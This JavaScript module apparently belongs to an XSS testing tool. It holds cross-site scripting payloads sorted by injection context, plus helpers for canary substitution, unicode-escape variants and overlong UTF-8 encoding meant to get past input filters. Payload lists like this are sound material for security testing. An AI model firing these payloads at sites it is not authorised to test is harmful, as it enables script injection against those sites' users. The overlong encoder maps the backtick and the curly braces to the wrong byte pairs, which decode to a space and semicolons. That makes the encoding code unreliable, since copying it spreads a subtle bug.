const BREAKOUT = '</script><script>alert(1)</script>';

const payloads = {
  html: [
    '<script>alert(1)</script>',
    '"><img src=x onerror=alert(1)>',
    '<svg onload=alert(1)>',
    '<details open ontoggle=alert(1)>',
    '<marquee onstart=alert(1)>',
    '<svg><a><animate attributeName=href values=javascript:alert(1) /><text x=20 y=20>Click</text></a></svg>',
    '<script src="data:text/javascript,alert(1)"></script>',
    '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>',
  ],
  attribute: [
    '"><img src=x onerror=alert(1)>',
    '" onmouseover="alert(1)',
    '" autofocus onfocus=alert(1) x="',
    "'><svg onload=alert(1)>",
    "' onmouseover='alert(1)",
  ],
  tag: [
    '><script>alert(1)</script>',
    '><img src=x onerror=alert(1)>',
  ],
  script: [BREAKOUT],
  'script-string:single': [BREAKOUT, "';alert(1)//"],
  'script-string:double': [BREAKOUT, '";alert(1)//'],
  'script-string:backtick': [BREAKOUT, '`;alert(1)//', '${alert(1)}'],
};

const extraPayloads = {};

export function setExtraPayloads(context, list) {
  extraPayloads[context] = list;
}

export function payloadsFor(context) {
  return [...(payloads[context] || payloads.html), ...(extraPayloads[context] || [])];
}

export function withCanary(payload, canary) {
  const value = String(canary).replace(/\D/g, '') || '1';
  return payload
    .replace(/alert\(\s*1\s*\)/g, `alert(${value})`)
    .replace(/\\u0061lert\(\s*1\s*\)/g, `\\u0061lert(${value})`);
}

export function payloadVariantsFor(context) {
  const base = payloadsFor(context);
  const variants = [...base];
  if (context === 'script' || context?.startsWith('script-string:')) {
    for (const payload of base) {
      variants.push(payload.replace(/alert\(1\)/g, '\\u0061lert(1)'));
    }
  }
  return [...new Set(variants)];
}

export function overlongEncode(payload) {
  return encodeURIComponent(payload)
    .replace(/%3C/gi, '%C0%BC')
    .replace(/%3E/gi, '%C0%BE')
    .replace(/%7B/gi, '%C0%BB')
    .replace(/%7D/gi, '%C0%BD')
    .replace(/%60/gi, '%C0%A0')
    .replace(/\(/g, '%C0%A8')
    .replace(/\)/g, '%C0%A9');
}
